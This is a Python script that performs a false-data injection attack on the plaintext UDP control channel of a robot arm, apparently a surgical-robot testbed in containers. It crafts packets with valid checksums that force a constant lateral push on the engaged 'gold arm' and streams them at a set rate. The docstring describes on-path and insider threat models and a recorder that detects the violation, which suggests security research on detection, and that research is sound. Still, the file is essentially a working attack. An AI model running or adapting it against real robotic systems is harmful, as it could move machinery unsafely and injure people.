"""False-data injection into the plaintext u_struct hop (:36000).

Threat models:
  on-path (exposed bind): run from the attacker container, target robot IP.
  insider (secured bind): run with --network container:rst-robot, target
  127.0.0.1. Off-path against the secured bind is expected to fail (A2).

Injects a constant lateral push on the gold arm, engaged, with a valid
checksum and a distinct sequence range. Violates the script traffic
invariant (dely != 0), which the recorder detects.
"""
from __future__ import annotations

import argparse
import json
import time

import ravenlink


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="10.213.0.20")
    ap.add_argument("--port", type=int, default=36000)
    ap.add_argument("--rate", type=float, default=100.0)
    ap.add_argument("--duration", type=float, default=30.0)
    ap.add_argument("--delta", type=int, default=200, help="lateral microns per packet, gold arm")
    ap.add_argument("--seq-start", type=int, default=900000)
    args = ap.parse_args()

    n = int(args.rate * args.duration)
    payloads = [
        ravenlink.make_ustruct(args.seq_start + i, dely=(args.delta, 0), engaged=True)
        for i in range(n)
    ]
    t0 = time.time()
    stats = ravenlink.udp_send(payloads, (args.target, args.port), args.rate)
    print(json.dumps({
        "attack": "fdi_plain",
        "target": f"{args.target}:{args.port}",
        "seq_range": [args.seq_start, args.seq_start + n - 1],
        "delta_microns": args.delta,
        "start_wall": t0,
        **stats,
    }), flush=True)


if __name__ == "__main__":
    main()
